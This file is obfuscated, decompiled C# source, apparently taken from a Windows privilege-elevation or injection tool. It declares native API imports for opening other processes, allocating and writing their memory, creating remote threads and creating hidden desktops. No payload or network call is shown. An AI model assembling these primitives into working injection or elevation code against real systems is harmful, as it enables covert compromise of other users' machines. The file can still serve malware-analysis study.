using System;
using System.Runtime.InteropServices;
using System.Text;
using WbElevation.Helpers;
using iJGS0KSKPRob5vBdXYQ;
using kmDVaHMryI7Iud0MWO7;

namespace Si44GQZjOZUo8y5CaTo;

internal class eZ256sZBphwC8Vs8tIx
{
	internal static eZ256sZBphwC8Vs8tIx m1td6jUEdxw3GPnBL0x;

	[DllImport("kernel32.dll", EntryPoint = "IsWow64Process", SetLastError = true)]
	public static extern bool caUZYO8EAe(IntPtr P_0, out bool P_1);

	[DllImport("kernel32.dll", EntryPoint = "OpenProcess", SetLastError = true)]
	public static extern IntPtr noWZfubs83(uint P_0, bool P_1, uint P_2);

	[DllImport("kernel32.dll", EntryPoint = "CloseHandle", SetLastError = true)]
	public static extern bool S4ZZ34Og5v(IntPtr P_0);

	[DllImport("kernel32.dll", EntryPoint = "VirtualProtect")]
	public static extern bool qKFZrioaOd(IntPtr P_0, UIntPtr P_1, uint P_2, out uint P_3);

	[DllImport("kernel32.dll", EntryPoint = "DuplicateHandle", SetLastError = true)]
	public static extern bool H8qZ0CBO5y(IntPtr P_0, IntPtr P_1, IntPtr P_2, ref IntPtr P_3, uint P_4, bool P_5, uint P_6);

	[DllImport("kernel32.dll", EntryPoint = "ReadProcessMemory", SetLastError = true)]
	public static extern bool IiAZovPRES(IntPtr P_0, IntPtr P_1, IntPtr P_2, UIntPtr P_3, ref UIntPtr P_4);

	[DllImport("kernel32.dll", EntryPoint = "GetCurrentProcess", SetLastError = true)]
	public static extern IntPtr jBKZqcM70h();

	[DllImport("kernel32.dll", EntryPoint = "GetCurrentProcessId", SetLastError = true)]
	public static extern uint m12ZkDMAeo();

	[DllImport("kernel32.dll", EntryPoint = "SetLastError", SetLastError = true)]
	public static extern void H2dZPMgdFs(uint P_0);

	[DllImport("ntdll.dll", EntryPoint = "NtQueryInformationProcess", SetLastError = true)]
	private static extern int JDfZVcCb1E(IntPtr P_0, InternalStructs.PROCESSINFOCLASS P_1, ref InternalStructs.PROCESS_BASIC_INFORMATION P_2, uint P_3, ref uint P_4);

	public static int sMyZejkm8J(IntPtr P_0, InternalStructs.PROCESSINFOCLASS P_1, ref InternalStructs.PROCESS_BASIC_INFORMATION P_2, uint P_3, ref uint P_4)
	{
		int result = JDfZVcCb1E(P_0, P_1, ref P_2, P_3, ref P_4);
		if (Environment.Is64BitProcess)
		{
			ref IntPtr pebBaseAddress = ref P_2.PebBaseAddress;
			pebBaseAddress = kZxrX3UxrWFqWIGt2Ap(pebBaseAddress, Environment.SystemPageSize);
		}
		return result;
	}

	[DllImport("ntdll.dll", EntryPoint = "NtQueryInformationProcess", SetLastError = true)]
	public static extern int v1pZwe3vh4(IntPtr P_0, InternalStructs.PROCESSINFOCLASS P_1, ref InternalStructs.PROCESS_BASIC_INFORMATION P_2, uint P_3, ref uint P_4);

	[DllImport("kernel32.dll", EntryPoint = "VirtualAlloc", ExactSpelling = true, SetLastError = true)]
	public static extern IntPtr SbfZWRyDui(IntPtr P_0, UIntPtr P_1, uint P_2, uint P_3);

	[DllImport("kernel32.dll", EntryPoint = "VirtualFree", SetLastError = true)]
	public static extern bool su1ZDxFDil(IntPtr P_0, UIntPtr P_1, uint P_2);

	[DllImport("kernel32.dll", EntryPoint = "VirtualAllocEx", SetLastError = true)]
	public static extern IntPtr AXwZdXIv9O(IntPtr P_0, IntPtr P_1, UIntPtr P_2, uint P_3, uint P_4);

	[DllImport("kernel32.dll", EntryPoint = "WriteProcessMemory", SetLastError = true)]
	public static extern bool OsDZEwfAEw(IntPtr P_0, IntPtr P_1, IntPtr P_2, IntPtr P_3, out IntPtr P_4);

	[DllImport("kernel32.dll", CharSet = CharSet.Unicode, EntryPoint = "GetModuleHandleW", SetLastError = true)]
	public static extern IntPtr lFnZCjM3Il(string P_0);

	[DllImport("ntdll.dll", SetLastError = true)]
	public static extern uint NtCreateThreadEx(ref IntPtr threadHandle, uint desiredAccess, IntPtr objectAttributes, IntPtr processHandle, IntPtr startAddress, IntPtr parameter, bool inCreateSuspended, int stackZeroBits, int sizeOfStack, int maximumStackSize, IntPtr attributeList);

	[DllImport("ntdll.dll", SetLastError = true)]
	public static extern uint NtWaitForSingleObject(IntPtr Handle, bool Alertable, IntPtr TimeOut);

	[DllImport("ntdll.dll", SetLastError = true)]
	public static extern uint NtQueryInformationThread(IntPtr threadHandle, InternalStructs.THREADINFOCLASS threadInformationClass, IntPtr threadInformation, uint threadInformationLength, out uint returnLength);

	[DllImport("kernel32.dll", CharSet = CharSet.Unicode, EntryPoint = "CreateProcessW", SetLastError = true)]
	public static extern bool Vw4ZyBBhxH(string P_0, StringBuilder P_1, IntPtr P_2, IntPtr P_3, bool P_4, uint P_5, IntPtr P_6, string P_7, IntPtr P_8, out InternalStructs.PROCESS_INFORMATION P_9);

	[DllImport("user32.dll", CharSet = CharSet.Unicode, EntryPoint = "OpenDesktopW", SetLastError = true)]
	public static extern IntPtr CjIZxiECHm(string P_0, uint P_1, bool P_2, InternalStructs.DESKTOP_ACCESS P_3);

	[DllImport("user32.dll", CharSet = CharSet.Unicode, EntryPoint = "CreateDesktopW", SetLastError = true)]
	public static extern IntPtr W39ZhJWTIx(string P_0, string P_1, IntPtr P_2, uint P_3, InternalStructs.DESKTOP_ACCESS P_4, IntPtr P_5);

	[DllImport("ole32.dll", EntryPoint = "CoCreateInstance")]
	public static extern int abUZFP6fAt(ref Guid P_0, IntPtr P_1, uint P_2, ref Guid P_3, out IntPtr P_4);

	[DllImport("ole32.dll", EntryPoint = "CoSetProxyBlanket")]
	public static extern int NjWZbrorR8(IntPtr P_0, uint P_1, uint P_2, IntPtr P_3, uint P_4, uint P_5, IntPtr P_6, uint P_7);

	[DllImport("oleaut32.dll", EntryPoint = "SysStringByteLen")]
	public static extern IntPtr ihrZcWfYlK(IntPtr P_0);

	[DllImport("oleaut32.dll", EntryPoint = "SysAllocStringByteLen")]
	public static extern IntPtr avoZ7PYNLW(byte[] P_0, uint P_1);

	[DllImport("user32.dll", EntryPoint = "CloseDesktop", SetLastError = true)]
	public static extern bool mtbZvt7MYZ(IntPtr P_0);

	public eZ256sZBphwC8Vs8tIx()
	{
		MihPRtUhiEEF3YffBGF();
		KqWuZJUFDOFMv2qQCYo();
		base._002Ector();
		int num = 0;
		if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_bed5d4f0a03148a6a1267041c003d632 == 0)
		{
			num = 0;
		}
		switch (num)
		{
		case 0:
			break;
		}
	}

	internal static IntPtr kZxrX3UxrWFqWIGt2Ap(IntPtr P_0, int P_1)
	{
		return P_0 + P_1;
	}

	internal static bool fUM09HUCSNTnODu2U8j()
	{
		return m1td6jUEdxw3GPnBL0x == null;
	}

	internal static eZ256sZBphwC8Vs8tIx pBWiXWUym40GlWCNF8s()
	{
		return m1td6jUEdxw3GPnBL0x;
	}

	internal static void MihPRtUhiEEF3YffBGF()
	{
		jrtxoAM3Ka8sl6FpDcw.VABMchanGb();
	}

	internal static void KqWuZJUFDOFMv2qQCYo()
	{
		XU91ICSMIUXLwtJ44QM.xR0PMLbeVc();
	}
}
